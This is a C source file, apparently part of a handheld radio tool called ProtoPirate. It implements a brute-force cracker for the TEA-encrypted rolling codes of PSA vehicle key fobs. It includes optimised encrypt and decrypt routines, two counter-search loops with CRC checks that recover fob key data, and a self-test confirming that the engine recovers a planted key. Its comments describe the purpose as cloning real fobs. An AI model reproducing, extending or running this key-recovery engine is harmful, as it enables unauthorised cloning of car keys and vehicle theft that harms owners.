#include "psa_crypto_bf.h"
#include "psa_crypto.h"

#define TEA_DELTA  0x9E3779B9U
#define TEA_ROUNDS 32

#define BRUTEFORCE_PROGRESS_INTERVAL 4096U

#pragma GCC optimize("O3", "unroll-loops")

typedef struct {
    uint32_t s0[TEA_ROUNDS];
    uint32_t s1[TEA_ROUNDS];
} PsaTeaSchedule;

static void bruteforce_tea_build_schedule(const uint32_t* key, PsaTeaSchedule* out) {
    for(int i = 0; i < TEA_ROUNDS; i++) {
        uint32_t sum0 = (uint32_t)((uint64_t)i * TEA_DELTA);
        uint32_t sum1 = (uint32_t)((uint64_t)(i + 1) * TEA_DELTA);
        out->s0[i] = key[sum0 & 3] + sum0;
        out->s1[i] = key[(sum1 >> 11) & 3] + sum1;
    }
}

static inline void
    bruteforce_tea_encrypt_with_schedule(uint32_t* v0, uint32_t* v1, const PsaTeaSchedule* sched) {
    uint32_t a = *v0, b = *v1;
#pragma GCC unroll 32
    for(int i = 0; i < TEA_ROUNDS; i++) {
        a += (sched->s0[i] ^ (((b >> 5) ^ (b << 4)) + b));
        b += (sched->s1[i] ^ (((a >> 5) ^ (a << 4)) + a));
    }
    *v0 = a;
    *v1 = b;
}

static inline void bruteforce_tea_decrypt(uint32_t* v0, uint32_t* v1, const uint32_t* key) {
    uint32_t a = *v0, b = *v1;
    const uint32_t k[4] = {key[0], key[1], key[2], key[3]};
    uint32_t sum = TEA_DELTA * TEA_ROUNDS;
#pragma GCC unroll 32
    for(int i = 0; i < TEA_ROUNDS; i++) {
        uint32_t temp = k[(sum >> 11) & 3] + sum;
        sum = sum - TEA_DELTA;
        b = b - (temp ^ (((a >> 5) ^ (a << 4)) + a));
        temp = k[sum & 3] + sum;
        a = a - (temp ^ (((b >> 5) ^ (b << 4)) + b));
    }
    *v0 = a;
    *v1 = b;
}

static void bruteforce_fill_state_from_buffer(BruteForceState* state, uint8_t* buffer) {
    state->decrypted_button = (buffer[5] >> 4) & 0xF;
    state->decrypted_serial = ((uint32_t)buffer[3] << 8) | ((uint32_t)buffer[2] << 16) |
                              (uint32_t)buffer[4];
    state->decrypted_counter = ((uint32_t)buffer[7] << 8) | ((uint32_t)buffer[6] << 16) |
                               (uint32_t)buffer[8] | (((uint32_t)buffer[5] & 0xF) << 24);
    state->decrypted_crc = (uint16_t)buffer[9];
    state->decrypted_seed = state->decrypted_serial;
    state->decrypted_type = 0x36;
}

void psa_brute_force_run(BruteForceState* state) {
    uint8_t buffer[48] = {0};
    psa_crypto_setup_byte_buffer(buffer, state->key1_low, state->key1_high, state->key2_low);
    uint32_t w0, w1;
    psa_crypto_prepare_tea_data(buffer, &w0, &w1);

    state->progress_current = 0;
    state->progress_total =
        (PSA_CRYPTO_BF1_END - PSA_CRYPTO_BF1_START) + (PSA_CRYPTO_BF2_END - PSA_CRYPTO_BF2_START);
    state->status = BRUTEFORCE_STATUS_RUNNING;

    PsaTeaSchedule bf1_sched;
    bruteforce_tea_build_schedule(psa_crypto_bf1_key_schedule, &bf1_sched);

    for(uint32_t counter = PSA_CRYPTO_BF1_START; counter < PSA_CRYPTO_BF1_END; counter++) {
        if(state->cancel) {
            state->status = BRUTEFORCE_STATUS_CANCELLED;
            return;
        }
        if((counter & (BRUTEFORCE_PROGRESS_INTERVAL - 1)) == 0) {
            state->progress_current = counter - PSA_CRYPTO_BF1_START;
        }

        uint32_t wk2 = PSA_CRYPTO_BF1_CONST_U4;
        uint32_t wk3 = counter;
        bruteforce_tea_encrypt_with_schedule(&wk2, &wk3, &bf1_sched);
        uint32_t wk0 = (counter << 8) | 0x0E;
        uint32_t wk1 = PSA_CRYPTO_BF1_CONST_U5;
        bruteforce_tea_encrypt_with_schedule(&wk0, &wk1, &bf1_sched);
        uint32_t working_key[4] = {wk0, wk1, wk2, wk3};

        uint32_t dec_v0 = w0;
        uint32_t dec_v1 = w1;
        bruteforce_tea_decrypt(&dec_v0, &dec_v1, working_key);

        if((counter & 0xFFFFFF) == (dec_v0 >> 8)) {
            uint8_t crc = psa_crypto_tea_crc(dec_v0, dec_v1);
            if(crc == (dec_v1 & 0xFF)) {
                psa_crypto_unpack_tea_result_to_buffer(buffer, dec_v0, dec_v1);
                bruteforce_fill_state_from_buffer(state, buffer);
                state->progress_current = counter - PSA_CRYPTO_BF1_START;
                state->status = BRUTEFORCE_STATUS_FOUND;
                return;
            }
        }
    }

    state->progress_current = PSA_CRYPTO_BF1_END - PSA_CRYPTO_BF1_START;

    for(uint32_t counter = PSA_CRYPTO_BF2_START; counter < PSA_CRYPTO_BF2_END; counter++) {
        if(state->cancel) {
            state->status = BRUTEFORCE_STATUS_CANCELLED;
            return;
        }
        if((counter & (BRUTEFORCE_PROGRESS_INTERVAL - 1)) == 0) {
            state->progress_current =
                (PSA_CRYPTO_BF1_END - PSA_CRYPTO_BF1_START) + (counter - PSA_CRYPTO_BF2_START);
        }

        uint32_t working_key[4] = {
            psa_crypto_bf2_key_schedule[0] ^ counter,
            psa_crypto_bf2_key_schedule[1] ^ counter,
            psa_crypto_bf2_key_schedule[2] ^ counter,
            psa_crypto_bf2_key_schedule[3] ^ counter,
        };
        uint32_t dec_v0 = w0;
        uint32_t dec_v1 = w1;
        bruteforce_tea_decrypt(&dec_v0, &dec_v1, working_key);

        if((counter & 0xFFFFFF) == (dec_v0 >> 8)) {
            psa_crypto_unpack_tea_result_to_buffer(buffer, dec_v0, dec_v1);
            uint8_t crc_buffer[6] = {
                (uint8_t)((dec_v0 >> 24) & 0xFF),
                (uint8_t)((dec_v0 >> 8) & 0xFF),
                (uint8_t)((dec_v0 >> 16) & 0xFF),
                (uint8_t)(dec_v0 & 0xFF),
                (uint8_t)((dec_v1 >> 24) & 0xFF),
                (uint8_t)((dec_v1 >> 16) & 0xFF),
            };
            uint16_t crc16 = psa_crypto_crc16_bf2(crc_buffer, 6);
            uint16_t expected_crc = (uint16_t)(dec_v1 & 0xFFFF);
            if(crc16 == expected_crc) {
                bruteforce_fill_state_from_buffer(state, buffer);
                state->progress_current =
                    (PSA_CRYPTO_BF1_END - PSA_CRYPTO_BF1_START) + (counter - PSA_CRYPTO_BF2_START);
                state->status = BRUTEFORCE_STATUS_FOUND;
                return;
            }
        }
    }

    state->status = BRUTEFORCE_STATUS_NOT_FOUND;
}

// --------------------------------------------------------------------------- //
// Self-test. The brute force shipped with NO automated verification: a silent
// break here means the cracker quietly stops recovering keys and you only find
// out when a real fob won't clone. Everything below is deterministic and
// host-runnable (scripts/crypto_selftest/), ~instant, and asserts the engine
// actually recovers a planted key - not just that the cipher looks plausible.
// --------------------------------------------------------------------------- //
static uint32_t psa_selftest_rand(uint32_t* s) {
    *s = (*s) * 1664525u + 1013904223u;
    return *s;
}

bool psa_crypto_self_test(void) {
    // T1: the scheduled encrypt and the inline decrypt are exact inverses, over
    //     random (v0,v1) and random keys. T2: the precomputed schedule matches
    //     the plain reference encrypt (so the optimisation can't silently drift).
    uint32_t seed = 0x50A0C0DEu;
    for(int t = 0; t < 64; t++) {
        uint32_t key[4] = {
            psa_selftest_rand(&seed), psa_selftest_rand(&seed),
            psa_selftest_rand(&seed), psa_selftest_rand(&seed)};
        PsaTeaSchedule sched;
        bruteforce_tea_build_schedule(key, &sched);
        uint32_t v0 = psa_selftest_rand(&seed), v1 = psa_selftest_rand(&seed);
        uint32_t e0 = v0, e1 = v1;
        bruteforce_tea_encrypt_with_schedule(&e0, &e1, &sched);
        uint32_t d0 = e0, d1 = e1;
        bruteforce_tea_decrypt(&d0, &d1, key);
        if(d0 != v0 || d1 != v1) return false;
#if PROTOPIRATE_WITH_ENCODER
        uint32_t p0 = v0, p1 = v1;
        psa_crypto_tea_encrypt(&p0, &p1, key);
        if(p0 != e0 || p1 != e1) return false;
#endif
    }

    // T3a: end-to-end BF1 recovery. Plant a valid ciphertext for a known counter
    //      near the start of the BF1 window and confirm psa_brute_force_run finds
    //      exactly it (status FOUND and progress == that counter's offset).
    {
        const uint32_t cnt = PSA_CRYPTO_BF1_START + 0x1357u;
        PsaTeaSchedule bf1;
        bruteforce_tea_build_schedule(psa_crypto_bf1_key_schedule, &bf1);
        uint32_t wk2 = PSA_CRYPTO_BF1_CONST_U4, wk3 = cnt;
        bruteforce_tea_encrypt_with_schedule(&wk2, &wk3, &bf1);
        uint32_t wk0 = (cnt << 8) | 0x0E, wk1 = PSA_CRYPTO_BF1_CONST_U5;
        bruteforce_tea_encrypt_with_schedule(&wk0, &wk1, &bf1);
        uint32_t wk[4] = {wk0, wk1, wk2, wk3};

        uint32_t dec_v0 = ((cnt & 0xFFFFFFu) << 8) | 0x5Au;
        uint32_t dec_v1 = 0x11223300u;                       // low byte -> CRC below
        uint8_t crc = psa_crypto_tea_crc(dec_v0, dec_v1);    // CRC ignores v1 low byte
        dec_v1 = (dec_v1 & 0xFFFFFF00u) | crc;

        PsaTeaSchedule wksched;
        bruteforce_tea_build_schedule(wk, &wksched);
        uint32_t w0 = dec_v0, w1 = dec_v1;
        bruteforce_tea_encrypt_with_schedule(&w0, &w1, &wksched);

        BruteForceState st = {0};
        uint8_t b2 = (uint8_t)(w0 >> 24), b3 = (uint8_t)(w0 >> 16);
        uint8_t b4 = (uint8_t)(w0 >> 8), b5 = (uint8_t)w0;
        uint8_t b6 = (uint8_t)(w1 >> 24), b7 = (uint8_t)(w1 >> 16);
        uint8_t b8 = (uint8_t)(w1 >> 8), b9 = (uint8_t)w1;
        st.key1_low = ((uint32_t)b4 << 24) | ((uint32_t)b5 << 16) | ((uint32_t)b6 << 8) | b7;
        st.key1_high = ((uint32_t)b2 << 8) | b3;
        st.key2_low = (uint16_t)(((uint32_t)b8 << 8) | b9);
        psa_brute_force_run(&st);
        if(st.status != BRUTEFORCE_STATUS_FOUND) return false;
        if(st.progress_current != (cnt - PSA_CRYPTO_BF1_START)) return false;
    }

    // T3b: BF2 path. A full run scans all of BF1 first, so verify the BF2
    //      iteration directly: derive its working key, confirm encrypt/decrypt
    //      round-trips and that the counter filter + CRC16 the loop tests fire.
    {
        const uint32_t cnt = PSA_CRYPTO_BF2_START + 0x2468u;
        uint32_t wk[4] = {
            psa_crypto_bf2_key_schedule[0] ^ cnt, psa_crypto_bf2_key_schedule[1] ^ cnt,
            psa_crypto_bf2_key_schedule[2] ^ cnt, psa_crypto_bf2_key_schedule[3] ^ cnt};
        uint32_t dec_v0 = ((cnt & 0xFFFFFFu) << 8) | 0xA5u;
        uint32_t dec_v1 = 0xCAFE0000u;                       // low 16 bits -> CRC16 below
        uint8_t cb[6] = {
            (uint8_t)(dec_v0 >> 24), (uint8_t)(dec_v0 >> 8), (uint8_t)(dec_v0 >> 16),
            (uint8_t)dec_v0, (uint8_t)(dec_v1 >> 24), (uint8_t)(dec_v1 >> 16)};
        dec_v1 = (dec_v1 & 0xFFFF0000u) | psa_crypto_crc16_bf2(cb, 6);

        PsaTeaSchedule wksched;
        bruteforce_tea_build_schedule(wk, &wksched);
        uint32_t w0 = dec_v0, w1 = dec_v1;
        bruteforce_tea_encrypt_with_schedule(&w0, &w1, &wksched);
        uint32_t r0 = w0, r1 = w1;
        bruteforce_tea_decrypt(&r0, &r1, wk);
        if(r0 != dec_v0 || r1 != dec_v1) return false;              // round-trips
        if((cnt & 0xFFFFFFu) != (r0 >> 8)) return false;            // counter filter
        uint8_t cb2[6] = {
            (uint8_t)(r0 >> 24), (uint8_t)(r0 >> 8), (uint8_t)(r0 >> 16),
            (uint8_t)r0, (uint8_t)(r1 >> 24), (uint8_t)(r1 >> 16)};
        if(psa_crypto_crc16_bf2(cb2, 6) != (uint16_t)(r1 & 0xFFFF)) return false;
    }

    return true;
}

int32_t psa_brute_force_thread_entry(void* arg) {
    BruteForceState* state = arg;
    psa_brute_force_run(state);

    if(state->on_done) {
        state->on_done(state->on_done_ctx);
    }
    return 0;
}
